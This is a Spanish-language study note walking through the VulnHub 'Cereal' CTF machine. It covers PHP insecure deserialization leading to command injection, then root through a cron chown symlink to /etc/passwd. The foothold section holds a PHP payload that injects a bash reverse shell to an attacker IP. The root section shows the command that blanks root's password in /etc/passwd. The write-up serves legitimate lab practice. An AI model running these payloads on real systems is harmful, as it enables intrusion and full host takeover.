---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/cereal-1,703/"
formato: máquina
leido: 
aliases:
  - VulnHub Cereal
  - Cereal
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-cereal

## De qué va

Máquina **Cereal** de VulnHub (Linux, Media). Cadena **web → root**: un vhost oculto tiene **deserialización insegura** de PHP (con el `.bak` que lo prueba), y el root es un **cron chown** abusado por **symlink** a `/etc/passwd`.

## Cadena en una línea

enum de vhost en `:44441` → `secure.cereal.ctf` con un "ping" que recibe un objeto serializado (`obj`) → `index.php.bak` filtra la clase `pingTest` (`unserialize` del user, `isValid=True` → `ping()` con `shell_exec`) → **deserialización → command injection** → `apache` → `pspy` ve cron root `chown -R rocky:apache /home/rocky/public_html` → **symlink** de `/etc/passwd` ahí → el cron lo hace escribible por `apache` → edito `/etc/passwd` (root sin pass) → `su root`.

## Foothold — deserialización insegura

> **Técnica:** [[MOC - Deserialización]] · [[Deserialización - cadena de gadgets]] · [[Fuzzing de subdominios y vhosts - matriz de referencia]] · [[Archivos .bak - fuga de código fuente]]
>
> 1. `gobuster vhost` en `:44441` → `secure.cereal.ctf` con un form de ping; el param `obj` es un objeto PHP serializado (`O:8:"pingTest":...`).
> 2. `ffuf` halla `index.php.bak`: `unserialize($_POST['obj'])` → `$obj->validate()`; si `$isValid` es true, `ping()` hace `shell_exec("ping -c 3 ".$this->ipAddress)`.
> 3. Construyo el objeto con `isValid=True` + `ipAddress="; bash -c '...'"`, lo serializo y POSTeo:
>    ```php
>    class pingTest { public $ipAddress="; bash -c 'bash -i >& /dev/tcp/<ip>/443 0>&1'"; public $isValid=True; }
>    echo urlencode(serialize(new pingTest));
>    ```
> 4. **Confirma:** reverse shell `apache`.

^foothold

## Root — symlink sobre cron chown

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (cron) · [[Abuso de cron - symlink a /etc/passwd]] · [[pspy]]
>
> 1. `pspy` → cron root `chown -R rocky:apache /home/rocky/public_html` (escribible por `apache` vía grupo).
> 2. `ln -s /etc/passwd /home/rocky/public_html/passwd` → el cron hace `/etc/passwd` propiedad del grupo `apache` (escribible).
> 3. Edito `/etc/passwd`: `root::0:0:root:/root:/bin/bash` (sin pass). `su root`.
> 4. **Confirma:** `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Deserialización - cadena de gadgets]] · [[Abuso de cron - symlink a /etc/passwd]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-cereal`)
- [ ] Candidato a zettel: **cron `chown -R` + symlink** — apuntar un symlink a `/etc/passwd` desde el dir que el cron chownea → te vuelve dueño/escribible el archivo sensible. Enlace naranja arriba.
- [ ] Candidato a fila de matriz: **`.bak` de PHP** como fuga de código fuente que habilita el gadget de deserialización.

## Notas

La deserialización necesitaba el **`.bak`** para ver la clase y armar el gadget (`isValid=True` activa el `shell_exec`). El root es el patrón **cron chown + symlink**: un `chown -R` recursivo sobre un dir que controlás te deja redirigir la propiedad de `/etc/passwd` con un enlace simbólico.
